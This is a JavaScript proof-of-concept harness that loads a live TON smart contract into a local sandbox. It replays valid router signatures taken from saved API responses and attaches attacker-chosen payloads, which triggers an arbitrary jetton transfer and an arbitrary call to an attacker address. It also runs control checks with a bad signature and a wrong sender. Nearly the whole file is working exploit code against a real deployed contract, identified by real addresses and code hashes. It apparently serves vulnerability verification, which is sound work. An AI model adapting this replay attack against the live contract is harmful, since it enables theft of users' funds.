const fs=require('fs');
const {Blockchain,createShardAccount,internal}=require('@ton/sandbox');
const {Cell,Address,beginCell,toNano}=require('@ton/core');
const tcrypto=require('@ton/crypto');
const DIR=__dirname;
const PUB=Buffer.from('ff69f2f4a11579cc0081e90a1570233e948d6baaf2a23876399422e0808f1e43','hex');
const R1raw='0:bfa775550d81077c2513bbdc0a89664203720ec78c587661b18d212c05221ea0';
const O1raw='0:bf3a5635006135917f701a5a31efc5791b0f61225d63313bc84cde1200efdfd6';
const ATT='0:000000000000000000000000000000000000000000000000000000000000beef';
function sd(R,jw){const r=Address.parse(R),j=Address.parse(jw);return Buffer.concat([Buffer.from([r.workChain&0xff]),r.hash,Buffer.from([j.workChain&0xff]),j.hash]);}
function findSigs(cell){let out=[];if(cell.bits.length===512&&cell.refs.length===0)out.push(cell);for(const r of cell.refs)out=out.concat(findSigs(r));return out;}
function extractRoute(d){
  const rows=[];
  for(const m of d.swapMessages||[]){ if(!m.payload)continue; const c=Cell.fromBase64(m.payload); const s=c.beginParse(); s.loadUint(32);s.loadUintBig(64);s.loadCoins(); const dest=s.loadAddress(); const sigs=findSigs(c); if(sigs.length) rows.push({dest:dest.toRawString(),sig:sigs[0].beginParse().loadBuffer(64)}); }
  return rows[0];
}
function makePayload(sig, destination, bodyCell, listenW, listenS, effectCell){
  const sigCell=beginCell().storeBuffer(sig).endCell();
  return beginCell().storeAddress(destination).storeAddress(listenW).storeAddress(listenS).storeRef(sigCell).storeRef(bodyCell).storeRef(effectCell).endCell();
}
function notificationBody(owner,payload,queryId=1n,amount=1000n){
  return beginCell().storeUint(0x7362d09c,32).storeUint(queryId,64).storeCoins(amount).storeAddress(owner).storeMaybeRef(payload).endCell();
}
async function send(bc,from,to,body){return bc.sendMessage(internal({from,to,value:toNano('0.2'),body}));}
function txTo(res,addr){return res.transactions.find(t=>t.inMessage&&t.inMessage.info&&t.inMessage.info.dest&&t.inMessage.info.dest.equals(addr));}
function outboundTo(tx,addr){if(!tx||!tx.outMessages)return null;for(const m of tx.outMessages.values()){if(m.info&&m.info.dest&&m.info.dest.equals(addr)&&!m.info.bounced)return m;}return null;}
(async()=>{
  const acc=JSON.parse(fs.readFileSync(`${DIR}/account_R1_115083759.json`));
  const code=Cell.fromBoc(Buffer.from(acc.code,'base64'))[0];
  const data=Cell.fromBoc(Buffer.from(acc.data,'base64'))[0];
  const out={pinned_masterchain_seqno:115083759,code_cell_hash:code.hash().toString('hex'),data_cell_hash:data.hash().toString('hex'),checks:{}};
  if(out.code_cell_hash!=='da0a9b8759208453e670441d6c41a119ab94fb8bd2a53a9e4c753988e4d579cd') throw new Error('code hash mismatch');
  // verify live API signatures from saved fresh API responses
  const jwUSDT='0:a81dde6ce205ab7ba88a5e2aa4f86457e10c0a71cdea1eb87cc5497bc8c15f52';
  const jwDACIK='0:f5c8b1b77304c39ce9f19a5cf0144dc195eb1eff115984b6796098f2bbd85593';
  const usdt=JSON.parse(fs.readFileSync(`${DIR}/api_R1_usdt.json`));
  const dacik=JSON.parse(fs.readFileSync(`${DIR}/api_R1_dacik.json`));
  const rUSDT=extractRoute(usdt), rDACIK=extractRoute(dacik);
  out.checks.usdt_dest_equals_R1=rUSDT.dest===R1raw;
  out.checks.usdt_sig_verifies=tcrypto.signVerify(sd(R1raw,jwUSDT),rUSDT.sig,PUB);
  out.checks.dacik_dest_equals_R1=rDACIK.dest===R1raw;
  out.checks.dacik_sig_verifies=tcrypto.signVerify(sd(R1raw,jwDACIK),rDACIK.sig,PUB);
  out.checks.dacik_sig_hex=rDACIK.sig.toString('hex');
  // sandbox with exact live code/data
  const R1=Address.parse(R1raw), O1=Address.parse(O1raw), attacker=Address.parse(ATT);
  const bc=await Blockchain.create();
  await bc.setShardAccount(R1,createShardAccount({address:R1,code,data,balance:BigInt(acc.balance)}));
  // 1) USDT signed notification -> arbitrary jetton transfer call
  const evilBody=beginCell().storeUint(0xf8a7ea5,32).storeUint(777n,64).storeCoins(1000000n).storeAddress(attacker).storeAddress(attacker).storeMaybeRef(null).storeCoins(0).storeMaybeRef(null).endCell();
  const payload=makePayload(rUSDT.sig,attacker,evilBody,attacker,attacker,beginCell().endCell());
  const nbody=notificationBody(O1,payload);
  const before=data.hash().toString('hex');
  const res=await send(bc,Address.parse(jwUSDT),R1,nbody);
  const tx=txTo(res,R1);
  out.checks.exploit_tx_aborted=tx.description.aborted;
  out.checks.exploit_exit_code=tx.description.computePhase.exitCode;
  const outm=outboundTo(tx,attacker);
  out.checks.exploit_outbound_found=!!outm;
  out.checks.exploit_outbound_body_matches=!!outm&&outm.body.equals(evilBody);
  // 2) DACIK non-whitelist signed notification -> arbitrary call
  const evilBody2=beginCell().storeUint(0xdeadbeef,32).endCell();
  const payload2=makePayload(rDACIK.sig,attacker,evilBody2,attacker,attacker,beginCell().endCell());
  const res2=await send(bc,Address.parse(jwDACIK),R1,notificationBody(O1,payload2));
  const tx2=txTo(res2,R1);
  out.checks.dacik_exploit_exit_code=tx2.description.computePhase.exitCode;
  const outm2=outboundTo(tx2,attacker);
  out.checks.dacik_outbound_body_matches=!!outm2&&outm2.body.equals(evilBody2);
  // 3) random signature control
  const bad=Buffer.alloc(64,0x7a);
  const res3=await send(bc,Address.parse(jwUSDT),R1,notificationBody(O1,makePayload(bad,attacker,evilBody2,attacker,attacker,beginCell().endCell())));
  const tx3=txTo(res3,R1);
  out.checks.bad_sig_aborted=tx3.description.aborted;
  out.checks.bad_sig_exit_code=tx3.description.computePhase.exitCode;
  // 4) wrong source control
  const res4=await send(bc,attacker,R1,notificationBody(O1,makePayload(rUSDT.sig,attacker,evilBody2,attacker,attacker,beginCell().endCell())));
  const tx4=txTo(res4,R1);
  out.checks.wrong_source_aborted=tx4.description.aborted;
  out.checks.wrong_source_exit_code=tx4.description.computePhase.exitCode;
  fs.writeFileSync(`${DIR}/fresh_harness_result.json`,JSON.stringify(out,null,1));
  console.log(JSON.stringify(out,null,2));
})().catch(e=>{console.error('FAILED',e);process.exit(1)});
